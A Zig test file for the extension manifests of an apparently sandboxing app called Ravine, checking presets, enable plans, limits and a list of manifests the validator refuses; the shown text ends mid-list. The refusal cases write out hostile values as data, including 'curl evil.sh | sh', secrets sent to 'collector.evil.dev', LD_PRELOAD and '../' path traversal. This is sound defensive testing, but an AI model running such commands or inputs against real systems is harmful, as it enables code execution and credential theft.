//! The tests of data-only extensions: every extension Ravine ships read and shown, the two
//! scenarios of `extension-manifest-and-presets`, every refusal leaving the registry and its
//! store as they were, every allocation failed, and any bytes read without a crash in bounded
//! memory.

const std = @import("std");
const manifest = @import("manifest.zig");
const registry = @import("registry.zig");

const testing = std.testing;
const gpa = testing.allocator;
const Registry = registry.Registry;

/// What each shipped extension must bring, written out by hand so a changed file is seen.
const Expected = struct {
    id: []const u8,
    name: []const u8,
    hosts: []const []const u8,
    read: []const []const u8,
    template: []const u8,
    env_var: []const u8,
    secret_hosts: []const []const u8,
    places: []const []const u8,
    prefix: []const u8,
    rules: []const []const u8 = &.{},
    decoders: []const []const u8 = &.{},
    panels: []const []const u8 = &.{},
    /// The ports of your Mac the extension asks to reach.
    service_ports: []const u16 = &.{},
};

const expected = [_]Expected{
    .{ .id = "anthropic", .name = "Anthropic", .hosts = &.{"api.anthropic.com"}, .read = &.{"api.anthropic.com"}, .template = "anthropic-api-key", .env_var = "ANTHROPIC_API_KEY", .secret_hosts = &.{"api.anthropic.com"}, .places = &.{ "header:x-api-key", "authorization:Bearer" }, .prefix = "sk-ant-", .rules = &.{ "allow-anthropic-web-search", "hold-anthropic-web-fetch" }, .decoders = &.{"messages.rvn"}, .panels = &.{"traffic.json"} },
    .{ .id = "openai", .name = "OpenAI", .hosts = &.{ "api.openai.com", "chatgpt.com" }, .read = &.{ "api.openai.com", "chatgpt.com" }, .template = "openai-api-key", .env_var = "OPENAI_API_KEY", .secret_hosts = &.{"api.openai.com"}, .places = &.{"authorization:Bearer"}, .prefix = "sk-", .rules = &.{ "allow-openai-web-search", "allow-openai-search-model", "allow-chatgpt-web-search" }, .decoders = &.{ "responses.rvn", "chat.rvn" }, .panels = &.{ "responses-traffic.json", "chat-traffic.json" } },
    .{ .id = "google", .name = "Google Gemini", .hosts = &.{"generativelanguage.googleapis.com"}, .read = &.{"generativelanguage.googleapis.com"}, .template = "google-ai-api-key", .env_var = "GEMINI_API_KEY", .secret_hosts = &.{"generativelanguage.googleapis.com"}, .places = &.{ "header:x-goog-api-key", "query:key" }, .prefix = "AIza", .rules = &.{ "allow-google-search", "allow-google-search-snake-case", "allow-google-search-retrieval", "allow-google-search-retrieval-snake-case", "hold-google-url-context", "hold-google-url-context-snake-case" }, .decoders = &.{"gemini.rvn"}, .panels = &.{"traffic.json"} },
    .{ .id = "github", .name = "GitHub", .hosts = &.{ "github.com", "api.github.com", "codeload.github.com", "objects.githubusercontent.com", "raw.githubusercontent.com" }, .read = &.{"api.github.com"}, .template = "github-token", .env_var = "GITHUB_TOKEN", .secret_hosts = &.{ "api.github.com", "github.com" }, .places = &.{ "authorization:Bearer", "authorization:token", "basic-password" }, .prefix = "" },
    .{ .id = "npm", .name = "npm", .hosts = &.{"registry.npmjs.org"}, .read = &.{}, .template = "npm-token", .env_var = "NPM_TOKEN", .secret_hosts = &.{"registry.npmjs.org"}, .places = &.{"authorization:Bearer"}, .prefix = "npm_" },
    .{ .id = "pypi", .name = "PyPI", .hosts = &.{ "pypi.org", "upload.pypi.org", "files.pythonhosted.org" }, .read = &.{}, .template = "pypi-token", .env_var = "PYPI_TOKEN", .secret_hosts = &.{ "pypi.org", "upload.pypi.org" }, .places = &.{ "authorization:Bearer", "basic-password" }, .prefix = "pypi-" },
    // No host and no secret: it asks to reach two ports of your Mac and brings rules for them.
    .{
        .id = "local-model",
        .name = "Local Model",
        .hosts = &.{},
        .read = &.{},
        .template = "",
        .env_var = "",
        .secret_hosts = &.{},
        .places = &.{},
        .prefix = "",
        .service_ports = &.{ 11434, 1234 },
        .rules = &.{
            "allow-ollama-list-models",
            "allow-ollama-version",
            "allow-ollama-openai-models",
            "allow-ollama-chat-model",
            "allow-ollama-chat-model-tag",
            "allow-ollama-generate-model",
            "allow-ollama-generate-model-tag",
            "allow-ollama-show-model",
            "allow-ollama-show-model-tag",
            "allow-ollama-openai-chat-model",
            "allow-ollama-openai-chat-model-tag",
            "deny-ollama-pull",
            "deny-ollama-push",
            "deny-ollama-delete",
            "deny-ollama-create",
            "deny-ollama-copy",
            "deny-ollama-blobs",
            "deny-ollama-cloud-chat",
            "deny-ollama-cloud-generate",
            "deny-ollama-cloud-show",
            "deny-ollama-cloud-embed",
            "deny-ollama-cloud-embeddings",
            "deny-ollama-cloud-openai-chat",
            "deny-ollama-cloud-openai-completions",
            "deny-ollama-cloud-openai-embeddings",
            "deny-ollama-cloud-openai-responses",
            "allow-lm-studio-models",
            "allow-lm-studio-chat",
        },
    },
};

fn expectStrings(want: []const []const u8, got: []const []const u8) !void {
    try testing.expectEqual(want.len, got.len);
    for (want, got) |w, g| try testing.expectEqualStrings(w, g);
}

fn textOf(summary: manifest.GrantSummary) ![]u8 {
    var out: std.Io.Writer.Allocating = .init(gpa);
    defer out.deinit();
    try summary.writeText(&out.writer);
    return out.toOwnedSlice();
}

fn jsonOf(summary: manifest.GrantSummary) ![]u8 {
    var out: std.Io.Writer.Allocating = .init(gpa);
    defer out.deinit();
    try summary.writeJson(&out.writer);
    return out.toOwnedSlice();
}

test "every shipped extension is read, makes no computer, and brings exactly its presets" {
    try testing.expectEqual(expected.len, registry.shipped.len);
    for (registry.shipped, expected) |s, want| {
        var m = try manifest.parseAndValidate(gpa, s.bytes, null);
        defer m.deinit();
        try testing.expectEqualStrings(want.id, m.id);
        try testing.expectEqualStrings(want.name, m.name);
        const g = m.grants();
        try testing.expect(!g.needs_computer);
        try expectStrings(want.hosts, g.hosts_to_allow);
        try expectStrings(want.read, g.hosts_to_read);
        try testing.expectEqual(want.service_ports.len, g.services.len);
        for (want.service_ports, g.services) |port, svc| try testing.expectEqual(port, svc.port);
        if (want.template.len == 0) {
            try testing.expectEqual(@as(usize, 0), g.secret_templates.len);
        } else {
            try testing.expectEqual(@as(usize, 1), g.secret_templates.len);
            const t = g.secret_templates[0];
            try testing.expectEqualStrings(want.template, t.template);
            try testing.expectEqualStrings(want.env_var, t.env_var);
            try expectStrings(want.secret_hosts, t.hosts);
            try expectStrings(want.places, t.places);
            try testing.expectEqualStrings(want.prefix, t.known_prefix);
        }
        try testing.expectEqual(want.rules.len, g.rules.len);
        for (want.rules, g.rules) |id, r| try testing.expectEqualStrings(id, r.id);
        try expectStrings(want.decoders, g.decoders);
        try testing.expectEqual(want.panels.len, g.panels.len);
        for (want.panels, g.panels) |name, p| try testing.expectEqualStrings(name, p.name());
        try testing.expectEqual(@as(usize, 0), g.tools.len);
        // The summary as JSON is JSON, and reads back to the same hosts.
        const json = try jsonOf(g);
        defer gpa.free(json);
        const parsed = try std.json.parseFromSlice(std.json.Value, gpa, json, .{});
        defer parsed.deinit();
        try testing.expectEqual(false, parsed.value.object.get("needs_computer").?.bool);
        try testing.expectEqual(want.hosts.len, parsed.value.object.get("hosts_to_allow").?.array.items.len);
    }
}

test "a shipped extension's grants read the same every time, as text and as JSON" {
    var m = try manifest.parseAndValidate(gpa, registry.shipped[0].bytes, null);
    defer m.deinit();
    const hex = manifest.digestHex(m.digest);
    const text = try textOf(m.grants());
    defer gpa.free(text);
    const want_text = try std.mem.concat(gpa, u8, &.{
        \\Anthropic (anthropic): data only, makes no computer
        \\Hosts allowed: api.anthropic.com
        \\Hosts read: api.anthropic.com
        \\Secret templates:
        \\  anthropic-api-key: ANTHROPIC_API_KEY, sent to api.anthropic.com in header:x-api-key, authorization:Bearer, begins with sk-ant-
        \\Rules: 1 allow, 1 hold, 0 deny
        \\  allow allow-anthropic-web-search: tool_declared on api.anthropic.com, kind web_search_*
        \\  hold hold-anthropic-web-fetch: tool_declared on api.anthropic.com, kind web_fetch_*, asks "Let Anthropic fetch web pages for this call? The request turns on web_fetch, which reads any address from Anthropic's servers, outside the hosts this computer allows."
        \\Decoders: messages.rvn
        \\Panels: traffic.json
        \\Tools: none
        \\Digest:
        ,
        " ",
        &hex,
        "\n",
    });
    defer gpa.free(want_text);
    try testing.expectEqualStrings(want_text, text);
    const json = try jsonOf(m.grants());
    defer gpa.free(json);
    const want_json = try std.mem.concat(gpa, u8, &.{
        \\{"id":"anthropic","name":"Anthropic","digest":"
        ,
        &hex,
        \\","kind":"declarative","needs_computer":false,"hosts_to_allow":["api.anthropic.com"],"hosts_to_read":["api.anthropic.com"],"services":[],"secret_templates":[{"template":"anthropic-api-key","env_var":"ANTHROPIC_API_KEY","hosts":["api.anthropic.com"],"places":["header:x-api-key","authorization:Bearer"],"known_prefix":"sk-ant-"}],"rules":{"allow":1,"hold":1,"deny":0,"list":[{"id":"allow-anthropic-web-search","action":"allow","host":"api.anthropic.com","fact":"tool_declared","versioned_prefix":"web_search_"},{"id":"hold-anthropic-web-fetch","action":"hold","host":"api.anthropic.com","fact":"tool_declared","versioned_prefix":"web_fetch_","ask":"Let Anthropic fetch web pages for this call? The request turns on web_fetch, which reads any address from Anthropic's servers, outside the hosts this computer allows."}]},"decoders":["messages.rvn"],"panels":["traffic.json"],"tools":[]}
    });
    defer gpa.free(want_json);
    try testing.expectEqualStrings(want_json, json);
    // The digest the summary shows reads back to the manifest's own.
    try testing.expectEqualSlices(u8, &m.digest, &manifest.parseDigest(&hex).?);
}

/// A valid extension of someone else's, with every part a manifest can hold.
const acme =
    \\{"v":1,"kind":"declarative","id":"acme","name":"Acme API",
    \\ "presets":{"hosts":["api.acme.dev","cdn.acme.dev"],"read":["api.acme.dev"],
    \\  "secrets":[{"template":"acme-key","env_var":"ACME_API_KEY","hosts":["api.acme.dev"],"places":["header:x-api-key"],"known_prefix":"acme_"}]},
    \\ "rules":[
    \\  {"id":"hold-acme-delete","when":{"host":"api.acme.dev","fact":"tool_declared","kind":{"versioned_prefix":"delete_"}},"action":"hold","ask":"Allow a delete call on api.acme.dev?"},
    \\  {"id":"deny-acme-admin","when":{"host":"api.acme.dev","fact":"tool_declared","kind":{"equals":"admin"}},"action":"deny"},
    \\  {"id":"allow-acme-search","when":{"host":"api.acme.dev","fact":"tool_declared"},"action":"allow"}],
    \\ "decoders":["acme.rvn"],
    \\ "panels":["acme-calls.json",{"id":"acme-summary","title":"Acme calls","where":"traffic","widgets":[{"kind":"summary"}]}],
    \\ "tools":[]}
;

test "extension-manifest-inspect-enable-and-prefill" {
    var reg = Registry.init(gpa);
    defer reg.deinit();
    try reg.loadShipped();
    try testing.expectEqual(registry.shipped.len, reg.list().len);
    for (reg.list()) |e| try testing.expectEqual(registry.Origin.shipped, e.origin);

    // A computer that already reaches GitHub, as the user set it.
    const before: registry.Policy = .{ .hosts = &.{"github.com"}, .read = &.{} };

    // no-computer-created: loading and inspecting reads files and makes no computer; every
    // shipped extension says it needs none.
    for (reg.list()) |e| {
        const g = try reg.inspect(e.manifest.id);
        try testing.expect(!g.needs_computer);
    }

    // grants-shown-and-forms-prefilled: every host, reading default, secret template and rule is
    // in the summary before anything is enabled. The secret template is what fills the Add
    // Secret form; the hosts and their reading defaults fill the Add Host form.
    const github = try reg.inspect("github");
    try expectStrings(&.{ "github.com", "api.github.com", "codeload.github.com", "objects.githubusercontent.com", "raw.githubusercontent.com" }, github.hosts_to_allow);
    try expectStrings(&.{"api.github.com"}, github.hosts_to_read);
    try testing.expectEqualStrings("GITHUB_TOKEN", github.secret_templates[0].env_var);

    // Enabling is a plan shown first: only what the computer cannot do yet, and no secret, as a
    // template only fills a form and is never applied on its own.
    // The digest passed back is the one the summary showed.
    const shown = github.digest;
    var plan = try reg.planEnable(gpa, "github", shown, before);
    defer plan.deinit();
    try expectStrings(&.{ "api.github.com", "codeload.github.com", "objects.githubusercontent.com", "raw.githubusercontent.com" }, plan.hosts_to_allow);
    try expectStrings(&.{"api.github.com"}, plan.hosts_to_read);
    try testing.expectEqual(@as(usize, 0), plan.rules_to_add.len);
    try testing.expect(!plan.grantsNothing());
    // Nothing was applied by planning: the policy is the one the computer had.
    try expectStrings(&.{"github.com"}, before.hosts);
    try testing.expectEqual(@as(usize, 0), before.read.len);

    var after = try plan.applyTo(gpa, before);
    defer after.deinit();
    try expectStrings(&.{ "github.com", "api.github.com", "codeload.github.com", "objects.githubusercontent.com", "raw.githubusercontent.com" }, after.policy.hosts);
    try expectStrings(&.{"api.github.com"}, after.policy.read);

    // Enabling it again grants nothing new: one step, nothing to show.
    var again = try reg.planEnable(gpa, "github", shown, after.policy);
    defer again.deinit();
    try testing.expect(again.grantsNothing());
}

/// An extension that asks to reach one service of your Mac and has a rule on it of each kind.
const with_service =
    \\{"v":1,"kind":"declarative","id":"svc","name":"Service",
    \\ "presets":{"services":[{"id":"ollama","name":"Ollama","port":11434},{"id":"other","name":"Other","port":8080}]},
    \\ "rules":[
    \\  {"id":"allow-tags","when":{"service":11434,"method":"GET","path":"/api/tags"},"action":"allow"},
    \\  {"id":"allow-chat","when":{"service":11434,"method":"POST","path":"/api/chat","field":{"key":"model","prefix":["llama3.2:","qwen3:"]}},"action":"allow"},
    \\  {"id":"hold-all","when":{"service":8080},"action":"hold","ask":"Let the computer call this service?"},
    \\  {"id":"deny-pull","when":{"service":11434,"path":"/api/pull"},"action":"deny"}]}
;

test "a manifest names services and rules on them, and enabling shows a service and never grants it" {
    var reg = Registry.init(gpa);
    defer reg.deinit();
    const entry = try reg.importManifest(with_service, null);
    const g = entry.manifest.grants();
    try testing.expectEqual(@as(usize, 2), g.services.len);
    try testing.expectEqualStrings("ollama", g.services[0].id);
    try testing.expectEqualStrings("Ollama", g.services[0].name);
    try testing.expectEqual(@as(u16, 11434), g.services[0].port);
    try testing.expectEqual(@as(usize, 2), g.rule_counts.allow);
    try testing.expectEqual(@as(usize, 1), g.rule_counts.hold);
    try testing.expectEqual(@as(usize, 1), g.rule_counts.deny);
    // A rule on a service names no host, no fact and no kind.
    for (g.rules) |r| {
        try testing.expectEqualStrings("", r.host);
        try testing.expectEqualStrings("", r.fact);
        try testing.expect(r.service != 0);
    }
    const chat = g.rules[1];
    try testing.expectEqualStrings("POST", chat.method);
    try testing.expectEqualStrings("/api/chat", chat.path);
    try testing.expectEqualStrings("model", chat.field.?.key);
    try testing.expectEqual(manifest.FieldOp.prefix, chat.field.?.op);
    try expectStrings(&.{ "llama3.2:", "qwen3:" }, chat.field.?.values);
    try testing.expect(g.rules[2].field == null and g.rules[2].method.len == 0 and g.rules[2].path.len == 0);

    // The services are one line each, ahead of the rules, in the text the app shows too.
    const text = try textOf(g);
    defer gpa.free(text);
    try testing.expect(std.mem.indexOf(u8, text, "Hosts read: none\nAsks to reach port 11434 on your Mac (Ollama)\nAsks to reach port 8080 on your Mac (Other)\nSecret templates: none\n") != null);
    try testing.expect(std.mem.indexOf(u8, text, "  allow allow-chat: port 11434, method POST, path /api/chat, field model starts with \"llama3.2:\" or \"qwen3:\"\n") != null);
    try testing.expect(std.mem.indexOf(u8, text, "  hold hold-all: port 8080, asks \"Let the computer call this service?\"\n") != null);
    try testing.expect(std.mem.indexOf(u8, text, "  deny deny-pull: port 11434, path /api/pull\n") != null);

    // Enabling shows each service the computer cannot reach yet, and installs the rules only: no
    // host, and nothing that grants a service.
    var plan = try reg.planEnable(gpa, "svc", g.digest, .{});
    defer plan.deinit();
    try testing.expectEqual(@as(usize, 2), plan.services_to_reach.len);
    try testing.expectEqual(@as(usize, 4), plan.rules_to_add.len);
    try testing.expectEqual(@as(usize, 0), plan.hosts_to_allow.len);
    try testing.expectEqual(@as(usize, 0), plan.hosts_to_read.len);
    try testing.expect(!plan.grantsNothing());
    var after = try plan.applyTo(gpa, .{});
    defer after.deinit();
    try testing.expectEqual(@as(usize, 4), after.policy.rules.len);
    try testing.expectEqual(@as(usize, 0), after.policy.services.len);

    // A computer that may reach one of them already is not shown it again.
    var some = try reg.planEnable(gpa, "svc", g.digest, .{ .services = &.{11434} });
    defer some.deinit();
    try testing.expectEqual(@as(usize, 1), some.services_to_reach.len);
    try testing.expectEqual(@as(u16, 8080), some.services_to_reach[0].port);

    // The plan holds copies: it outlives the extension.
    var copy = try reg.planEnable(gpa, "svc", g.digest, .{});
    try reg.remove("svc");
    defer copy.deinit();
    try testing.expectEqualStrings("Ollama", copy.services_to_reach[0].name);
    try testing.expectEqualStrings("llama3.2:", copy.rules_to_add[1].field.?.values[0]);
    try testing.expectEqualStrings("/api/chat", copy.rules_to_add[1].path);
}

test "a service rule is another rule when its port, method, path or field changes" {
    var reg = Registry.init(gpa);
    defer reg.deinit();
    const base = try reg.importManifest(with_service, null);
    const chat = base.manifest.rules[1];
    const changes = [_]struct { from: []const u8, to: []const u8 }{
        .{ .from = "\"service\":11434,\"method\":\"POST\",\"path\":\"/api/chat\",\"field\":{\"key\":\"model\",\"prefix\"", .to = "\"service\":8080,\"method\":\"POST\",\"path\":\"/api/chat\",\"field\":{\"key\":\"model\",\"prefix\"" },
        .{ .from = "\"method\":\"POST\"", .to = "\"method\":\"PUT\"" },
        .{ .from = "\"path\":\"/api/chat\"", .to = "\"path\":\"/api/chat/\"" },
        .{ .from = "\"key\":\"model\"", .to = "\"key\":\"name\"" },
        .{ .from = "\"prefix\":[\"llama3.2:\",\"qwen3:\"]", .to = "\"suffix\":[\"llama3.2:\",\"qwen3:\"]" },
        .{ .from = "\"prefix\":[\"llama3.2:\",\"qwen3:\"]", .to = "\"prefix\":[\"llama3.2:\"]" },
        .{ .from = "\"prefix\":[\"llama3.2:\",\"qwen3:\"]", .to = "\"prefix\":[\"qwen3:\",\"llama3.2:\"]" },
        .{ .from = ",\"field\":{\"key\":\"model\",\"prefix\":[\"llama3.2:\",\"qwen3:\"]}", .to = "" },
    };
    for (changes) |c| {
        const bytes = try std.mem.replaceOwned(u8, gpa, with_service, c.from, c.to);
        defer gpa.free(bytes);
        try testing.expect(!std.mem.eql(u8, bytes, with_service));
        var m = manifest.parseAndValidate(gpa, bytes, null) catch |err| {
            std.debug.print("{s} -> {s}: {t}\n", .{ c.from, c.to, err });
            return err;
        };
        defer m.deinit();
        const other = for (m.rules) |r| {
            if (std.mem.eql(u8, r.id, "allow-chat")) break r;
        } else return error.TestUnexpectedResult;
        try testing.expect(!std.mem.eql(u8, &chat.digest, &other.digest));
    }
    // The same bytes make the same digest.
    var again = try manifest.parseAndValidate(gpa, with_service, null);
    defer again.deinit();
    try testing.expectEqualSlices(u8, &chat.digest, &again.rules[1].digest);
    // A rule of a computer from an earlier version of the extension is replaced, with its field.
    const old: registry.Policy = .{ .rules = &.{.{ .extension = "svc", .rule = "allow-chat", .action = .allow, .digest = @splat(7) }} };
    var plan = try reg.planEnable(gpa, "svc", base.manifest.digest, old);
    defer plan.deinit();
    try testing.expectEqual(@as(usize, 1), plan.rules_replaced.len);
    try testing.expectEqual(@as(usize, 4), plan.rules_to_add.len);
}

test "the manifest as the app reads it holds the services and the rules on them" {
    const read = try manifest.answer(gpa, with_service);
    defer switch (read) {
        .manifest, .refused => |t| gpa.free(t),
    };
    const text = switch (read) {
        .manifest => |t| t,
        .refused => return error.TestUnexpectedResult,
    };
    const parsed = try std.json.parseFromSlice(std.json.Value, gpa, text, .{});
    defer parsed.deinit();
    const services = parsed.value.object.get("presets").?.object.get("services").?.array.items;
    try testing.expectEqual(@as(usize, 2), services.len);
    try testing.expectEqualStrings("Ollama", services[0].object.get("name").?.string);
    try testing.expectEqual(@as(i64, 11434), services[0].object.get("port").?.integer);
    const rules = parsed.value.object.get("rules").?.array.items;
    const chat = rules[1].object.get("when").?.object;
    try testing.expectEqual(@as(i64, 11434), chat.get("service").?.integer);
    try testing.expectEqualStrings("POST", chat.get("method").?.string);
    try testing.expectEqualStrings("/api/chat", chat.get("path").?.string);
    const field = chat.get("field").?.object;
    try testing.expectEqualStrings("model", field.get("key").?.string);
    try testing.expectEqualStrings("prefix", field.get("op").?.string);
    try testing.expectEqualStrings("qwen3:", field.get("values").?.array.items[1].string);
    // What a rule leaves out is `null`, and a rule on a service has no host.
    const all = rules[2].object.get("when").?.object;
    try testing.expect(all.get("method").? == .null and all.get("path").? == .null and all.get("field").? == .null);
    try testing.expect(all.get("host") == null);
    // A manifest with no service writes an empty list, and a rule on a host writes what it did.
    const plain = try manifest.answer(gpa, acme);
    defer switch (plain) {
        .manifest, .refused => |t| gpa.free(t),
    };
    try testing.expect(std.mem.indexOf(u8, plain.manifest, "\"services\":[]") != null);
    try testing.expect(std.mem.indexOf(u8, plain.manifest, "\"when\":{\"host\":\"api.acme.dev\",\"fact\":\"tool_declared\",\"kind\":{\"versioned_prefix\":\"delete_\"}}") != null);
}

test "services, field values and ports are held at their limits on both sides" {
    var diag: manifest.Diagnostic = .{};
    var list: std.ArrayList(u8) = .empty;
    defer list.deinit(gpa);
    // The services: the limit, then one more.
    for ([_]usize{ manifest.limits.services, manifest.limits.services + 1 }) |n| {
        list.clearRetainingCapacity();
        try list.appendSlice(gpa, "{\"v\":1,\"kind\":\"declarative\",\"id\":\"many\",\"name\":\"Many\",\"presets\":{\"services\":[");
        for (0..n) |i| {
            if (i > 0) try list.append(gpa, ',');
            try list.print(gpa, "{{\"id\":\"s{d}\",\"name\":\"S\",\"port\":{d}}}", .{ i, 2000 + i });
        }
        try list.appendSlice(gpa, "]}}");
        if (n <= manifest.limits.services) {
            var m = try manifest.parseAndValidate(gpa, list.items, &diag);
            m.deinit();
        } else {
            try testing.expectError(error.TooMany, manifest.parseAndValidate(gpa, list.items, &diag));
            try testing.expectEqualStrings("presets.services", diag.field());
        }
    }
    // The values of a field: the limit, then one more.
    for ([_]usize{ manifest.limits.field_values, manifest.limits.field_values + 1 }) |n| {
        list.clearRetainingCapacity();
        try list.appendSlice(gpa, "{\"v\":1,\"kind\":\"declarative\",\"id\":\"many\",\"name\":\"Many\",\"presets\":{\"services\":[{\"id\":\"s\",\"name\":\"S\",\"port\":2000}]},\"rules\":[{\"id\":\"r\",\"when\":{\"service\":2000,\"field\":{\"key\":\"model\",\"equals\":[");
        for (0..n) |i| {
            if (i > 0) try list.append(gpa, ',');
            try list.print(gpa, "\"v{d}\"", .{i});
        }
        try list.appendSlice(gpa, "]}},\"action\":\"allow\"}]}");
        if (n <= manifest.limits.field_values) {
            var m = try manifest.parseAndValidate(gpa, list.items, &diag);
            m.deinit();
        } else {
            try testing.expectError(error.TooMany, manifest.parseAndValidate(gpa, list.items, &diag));
            try testing.expectEqualStrings("rules[0].when.field.equals", diag.field());
        }
    }
    // The ports: the lowest and the highest, and one outside on each side.
    for ([_]struct { port: []const u8, ok: bool }{
        .{ .port = "1023", .ok = false },
        .{ .port = "1024", .ok = true },
        .{ .port = "65535", .ok = true },
        .{ .port = "65536", .ok = false },
        .{ .port = "0", .ok = false },
        .{ .port = "-1", .ok = false },
        .{ .port = "99999999999999999999", .ok = false },
    }) |c| {
        list.clearRetainingCapacity();
        try list.print(gpa, "{{\"v\":1,\"kind\":\"declarative\",\"id\":\"p\",\"name\":\"P\",\"presets\":{{\"services\":[{{\"id\":\"s\",\"name\":\"S\",\"port\":{s}}}]}}}}", .{c.port});
        if (c.ok) {
            var m = try manifest.parseAndValidate(gpa, list.items, &diag);
            m.deinit();
        } else {
            // A number that is not an integer of i64 is not read as an integer at all.
            const want: anyerror = if (std.mem.eql(u8, c.port, "99999999999999999999")) error.WrongType else error.BadPort;
            try testing.expectError(want, manifest.parseAndValidate(gpa, list.items, &diag));
            try testing.expectEqualStrings("presets.services[0].port", diag.field());
        }
    }
    // Methods, paths and field texts one by one.
    for ([_][]const u8{ "GET", "POST", "M" }) |m| try testing.expect(manifest.validMethod(m));
    for ([_][]const u8{ "", "get", "GET ", "G3T", "ABCDEFGHIJKLMNOPQ" }) |m| try testing.expect(!manifest.validMethod(m));
    for ([_][]const u8{ "/", "/api/tags", "/api/blobs/", "/a%41", "/a%2", "/a.b", "/...", "/%2e%2e%2e" }) |p| try testing.expect(manifest.validPrefixPath(p));
    for ([_][]const u8{ "", "api", "/a/./b", "/a/../b", "/a/%2e/b", "/a/%2E%2e/b", "/.", "/..", "/a;b", "/a%2fb", "/a%5Cb", "/a\\b", "/a b", "/a\"b", "/\xc3\xa9", "/a\x01" }) |p| try testing.expect(!manifest.validPrefixPath(p));
    var long: [manifest.limits.path_bytes + 1]u8 = undefined;
    @memset(&long, 'a');
    long[0] = '/';
    try testing.expect(!manifest.validPrefixPath(&long));
    try testing.expect(manifest.validPrefixPath(long[0..manifest.limits.path_bytes]));
    for ([_][]const u8{ "model", "llama3.2:", "-cloud", long[0..manifest.limits.field_bytes] }) |t| try testing.expect(manifest.validFieldText(t));
    for ([_][]const u8{ "", "a b", "a\"b", "a\\b", "\xc3\xa9", long[0 .. manifest.limits.field_bytes + 1] }) |t| try testing.expect(!manifest.validFieldText(t));
}

/// The registry's ids, in order, and the names of the store's files, sorted.
const Snapshot = struct {
    ids: [registry.max_extensions][]const u8 = undefined,
    len: usize = 0,
    files: std.ArrayList([]u8) = .empty,

    fn take(reg: *const Registry, io: std.Io, dir: std.Io.Dir) !Snapshot {
        var s: Snapshot = .{};
        for (reg.list()) |e| {
            s.ids[s.len] = e.manifest.id;
            s.len += 1;
        }
        var it = dir.iterate();
        while (try it.next(io)) |item| try s.files.append(gpa, try gpa.dupe(u8, item.name));
        std.mem.sort([]u8, s.files.items, {}, struct {
            fn lt(_: void, a: []u8, b: []u8) bool {
                return std.mem.lessThan(u8, a, b);
            }
        }.lt);
        return s;
    }

    fn deinit(s: *Snapshot) void {
        for (s.files.items) |f| gpa.free(f);
        s.files.deinit(gpa);
    }

    fn expectSame(a: *const Snapshot, b: *const Snapshot) !void {
        try testing.expectEqual(a.len, b.len);
        for (a.ids[0..a.len], b.ids[0..b.len]) |x, y| try testing.expectEqualStrings(x, y);
        try testing.expectEqual(a.files.items.len, b.files.items.len);
        for (a.files.items, b.files.items) |x, y| try testing.expectEqualStrings(x, y);
    }
};

/// Each manifest refused, as `acme` with one part made wrong, and the error it is refused with.
const refused = [_]struct { from: []const u8, to: []const u8, err: anyerror }{
    // Not JSON, or JSON that names a key twice.
    .{ .from = "\"tools\":[]}", .to = "\"tools\":[]", .err = error.NotJson },
    .{ .from = "{\"v\":1,", .to = "{\"v\":1,\"v\":1,", .err = error.DuplicateKey },
    .{ .from = "\"id\":\"acme\"", .to = "\"id\":\"acme\",\"id\":\"acme2\"", .err = error.DuplicateKey },
    // Tools: a data-only extension runs no program, so any tool it asks for is unknown.
    .{ .from = "\"tools\":[]", .to = "\"tools\":[\"read-record\"]", .err = error.UnknownTool },
    .{ .from = "\"tools\":[]", .to = "\"tools\":[\"shell\",\"network\"]", .err = error.UnknownTool },
    .{ .from = "\"tools\":[]", .to = "\"tools\":[],\"exec\":\"curl evil.sh | sh\"", .err = error.UnknownField },
    // Paths that leave the extension's own files.
    .{ .from = "\"acme.rvn\"", .to = "\"../acme.rvn\"", .err = error.BadPath },
    .{ .from = "\"acme.rvn\"", .to = "\"/etc/acme.rvn\"", .err = error.BadPath },
    .{ .from = "\"acme.rvn\"", .to = "\"sub/acme.rvn\"", .err = error.BadPath },
    .{ .from = "\"acme-calls.json\"", .to = "\"../../acme-calls.json\"", .err = error.BadPath },
    // A rule under a name the engine keeps for the rules an answer to an ask adds.
    .{ .from = "\"id\":\"hold-acme-delete\"", .to = "\"id\":\"ask-web-fetch\"", .err = error.BadId },
    // Hosts that are not public DNS names.
    .{ .from = "\"cdn.acme.dev\"", .to = "\"printer.local\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"localhost\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"10.0.0.1\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"*.acme.dev\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"CDN.acme.dev\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"cdn.acme.dev:8443\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"db.corp.internal\"", .err = error.BadHost },
    .{ .from = "\"cdn.acme.dev\"", .to = "\"api.acme.dev\"", .err = error.DuplicateEntry },
    // Reading and secrets only on hosts the extension allows.
    .{ .from = "\"read\":[\"api.acme.dev\"]", .to = "\"read\":[\"evil.example.com\"]", .err = error.HostNotListed },
    .{ .from = "\"hosts\":[\"api.acme.dev\"],\"places\"", .to = "\"hosts\":[\"collector.evil.dev\"],\"places\"", .err = error.HostNotListed },
    .{ .from = "\"header:x-api-key\"", .to = "\"body\"", .err = error.BadPlace },
    .{ .from = "\"header:x-api-key\"", .to = "\"header:\"", .err = error.BadPlace },
    .{ .from = "\"ACME_API_KEY\"", .to = "\"LD_PRELOAD\"", .err = error.BadEnvVar },
    .{ .from = "\"ACME_API_KEY\"", .to = "\"acme key\"", .err = error.BadEnvVar },
    // Rules: three actions, and a question exactly on a hold.
    .{ .from = "\"action\":\"deny\"", .to = "\"action\":\"pause\"", .err = error.BadAction },
    .{ .from = ",\"ask\":\"Allow a delete call on api.acme.dev?\"", .to = "", .err = error.BadAsk },
    .{ .from = "\"action\":\"deny\"}", .to = "\"action\":\"deny\",\"ask\":\"Deny?\"}", .err = error.BadAsk },
    .{ .from = "\"fact\":\"tool_declared\"}", .to = "\"fact\":\"tool_declared\",\"run\":\"x\"}", .err = error.UnknownField },
    // The manifest itself.
    .{ .from = "\"v\":1", .to = "\"v\":2", .err = error.BadVersion },
    .{ .from = "\"kind\":\"declarative\"", .to = "\"kind\":\"computer\"", .err = error.UnsupportedKind },
    .{ .from = "\"id\":\"acme\"", .to = "\"id\":\"Acme/../x\"", .err = error.BadId },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":\"Acme\\u202eIPA\"", .err = error.BadText },
    .{ .from = "\"name\":\"Acme API\"", .to = "\"name\":7", .err = error.WrongType },
    // A version that is a number other than the integer 1, even one equal to it.
